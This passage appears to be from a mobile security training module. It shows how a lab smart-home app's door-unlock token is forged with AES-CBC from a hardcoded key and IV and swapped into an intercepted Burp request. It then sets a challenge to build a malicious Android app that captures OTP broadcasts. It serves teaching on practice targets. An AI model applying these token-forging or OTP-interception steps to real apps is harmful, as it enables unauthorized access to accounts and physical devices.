Looking at the `deriveAes128Key()` method (lines 32–36) shows that the AES encryption key is derived by hashing the key material using SHA-256 and taking the first 16 bytes of the result. This produces a 128-bit AES key. The same process is applied to the IV material, again using SHA-256 and keeping the first 16 bytes (lines 38–41). The algorithm used for encryption is also `AES/CBC/PKCS5Padding`, as shown in line 18. Finally, the string returned in base64 as shown in line 20.

After examining how the payload is structured and which cryptographic algorithm is used, we conclude that three components are required to craft the request body sent to the remote server.

- Payload: `frontdoor|UNLOCK|9999999999999` (The timestamp can be random)
- Encryption key: `Google|Pixel 8|shiba|shiba`
- Encryption IV: `HOME-1337`

Let’s navigate to [CyberChef](https://gchq.github.io/CyberChef/) to encrypt our payload. According to the encryption order observed earlier in the `CryptoUtils` class, the key and IV first need to be converted using SHA-256. The CyberChef configuration is shown in the following image.

![CyberChef interface showing SHA2-256 hash of "Google|Pixel 8|shiba|shiba" over 64 rounds, outputting "3a500b051ee18e84b8056808e27893be48f60fd9082e88873b3ee145d8c5fe77".](images/module-340-049.png)

The string `3a500b051ee18e84b8056808e27893be` represents the first 16 bytes (as shown in lines 33 and 39) of the SHA-256 hash derived from the encryption key material. The same process applies to the IV material. Next, we use CyberChef this time to encrypt the payload, using the configurations shown in the picture below.

![CyberChef interface encrypting "frontdoor|UNLOCK|9999999999999" with AES-CBC using provided key and IV, then Base64-encoding the output.](images/module-340-048.png)

Now that the ciphertext is crafted, let's capture the request using Burp, and change the captured parameter with the new one. Open Burp, navigate to `Proxy` → `Proxy Settings`, then under `Proxy Listeners`, select the current entry (`127.0.0.1:8080`) and click `Edit`. In the pop-up window, set the bind address to `Specific address` and enter your local IP. On your Android Virtual Device, go to `Settings` → `Internet` → `Android Wi-Fi`, tap the pencil icon, expand `Advanced options`, and under `Proxy`, choose `Manual`. Enter the host IP and port (e.g., `10.11.3.2:8080`). Ensure that the `Intercept is on` button is toggled on inside Burp Suite, and tap `FETCH TRANSACTIONS` in the app. Next, tap the `UNLOCK DOOR` in the app.

![Burp Suite intercepting a POST request to http://192.168.31.226:8000/unlock with JSON body containing apiKey "demo-client", doorId "frontdoor", and a token value.](images/module-340-047.png)

The request is successfully intercepted. We replace the value of the `token` parameter with the newly encrypted payload and click `Forward`. Returning to the application screen shows that the door is now unlocked.

![SmartHome Remote app showing "Door unlocked" with a checkmark, "Unlock Door" button, and a displayed HTB flag.](images/module-340-046.png)


# Skills Assessment
---

#### Challenge Description

This challenge is based on a ParcelTrack mobile application that implements a one-time password (OTP) login mechanism. Instead of delivering the OTP via a real SMS message, the application broadcasts the OTP using an implicit Android Intent.

During analysis of the application using JADX, you will notice the presence of a vulnerable broadcast receiver that listens for OTP messages. This design allows any other application on the device with a matching intent filter to receive the OTP.

Your task is **not to exploit the original application directly**, but to **replicate the attack scenario** by building a **malicious application** that abuses this behavior. The malicious app should be able to receive the OTP broadcast and complete the authentication flow independently.

#### Challenge Notes

- The legitimate ParcelTrack app must be running for the broadcast mechanism to exist.
- Valid credentials are already known (`psyduck/psyduck123!`) and can be reused.
- The application includes an auto-login mechanism that periodically requests an OTP from the backend.
- For the needs of this scenario, OTPs are broadcast via an Intent, not sent through real SMS.
- The notification pop-up is purely illustrative and exists only to demonstrate that the app is functional. The OTP number won't work.
- The hosts file of your AVD must be updated to include the hostname `m5parceltrack.com` since the communication protocol is HTTPS. To edit the hostname of an AVD, you first must boot the AVD in writable mode. Then issue the following commands to edit (replace the IP as appropriate).

```shell
~/Android/sdk/emulator/emulator -avd Pixel_3a_API_34 -netdelay none -netspeed full -dns-server 8.8.8.8 -writable-system
adb root
adb remount
adb shell mount -o rw,remount /system
adb shell 'echo "83.136.255.53   m5parceltrack.com" >> /system/etc/hosts'
adb shell mount -o ro,remount /system
adb shell reboot
```


